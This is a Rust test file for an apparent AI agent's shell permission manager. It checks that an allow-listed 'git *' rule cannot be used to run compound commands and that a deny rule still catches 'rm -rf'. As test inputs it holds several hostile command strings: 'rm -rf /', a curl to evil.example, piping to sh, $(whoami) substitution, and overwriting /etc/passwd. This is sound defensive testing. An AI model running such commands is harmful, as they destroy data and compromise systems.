//! Live allow/deny rules must not let a compound shell command ride an
//! allow-listed prefix (#558).

use std::collections::HashMap;

use kervan_core::permissions::manager::{
    PermissionManager, PermissionMode, PermissionResult, PermissionRule, ToolPermissionContext,
    DEFAULT_ASK_TIMEOUT_SECS,
};

fn context() -> ToolPermissionContext {
    ToolPermissionContext {
        mode: PermissionMode::Default,
        additional_search_dirs: Vec::new(),
        additional_write_dirs: Vec::new(),
        always_allow_rules: HashMap::new(),
        always_deny_rules: HashMap::new(),
        always_ask_rules: HashMap::new(),
        auto_allow_channels: HashMap::new(),
        ask_timeout_secs: DEFAULT_ASK_TIMEOUT_SECS,
        allow_temp_scratch_writes: true,
        persist_grants: true,
    }
}

fn with_allow(rule: &str) -> PermissionManager {
    let mut ctx = context();
    ctx.always_allow_rules.insert(
        "user".to_string(),
        vec![PermissionRule {
            tool_name: "Bash".to_string(),
            rule_content: Some(rule.to_string()),
        }],
    );
    PermissionManager::new(ctx)
}

#[test]
fn allow_glob_does_not_authorize_a_compound_shell_command() {
    let manager = with_allow("git *");

    for command in [
        "git status; rm -rf /",
        "git status && curl http://evil.example",
        "git log | sh",
        "git show $(whoami)",
        "git log > /etc/passwd",
    ] {
        let input = serde_json::json!({ "command": command }).to_string();
        assert!(
            matches!(
                manager.check_permission("Bash", Some(&input)),
                PermissionResult::Ask { .. }
            ),
            "allow glob must not authorize {command:?}"
        );
    }

    let plain = serde_json::json!({ "command": "git status" }).to_string();
    assert_eq!(
        manager.check_permission("Bash", Some(&plain)),
        PermissionResult::Allow
    );
}

#[test]
fn exact_interactive_grant_still_allows_the_approved_command() {
    let input = serde_json::json!({ "command": "git status && echo done" }).to_string();
    let manager = with_allow(&input);
    assert_eq!(
        manager.check_permission("Bash", Some(&input)),
        PermissionResult::Allow
    );
}

#[test]
fn deny_rule_still_matches_a_compound_shell_command() {
    let mut ctx = context();
    ctx.always_deny_rules.insert(
        "user".to_string(),
        vec![PermissionRule {
            tool_name: "Bash".to_string(),
            rule_content: Some("*rm -rf*".to_string()),
        }],
    );
    let manager = PermissionManager::new(ctx);
    let input = serde_json::json!({ "command": "git status; rm -rf /" }).to_string();
    assert!(matches!(
        manager.check_permission("Bash", Some(&input)),
        PermissionResult::Deny { .. }
    ));
}
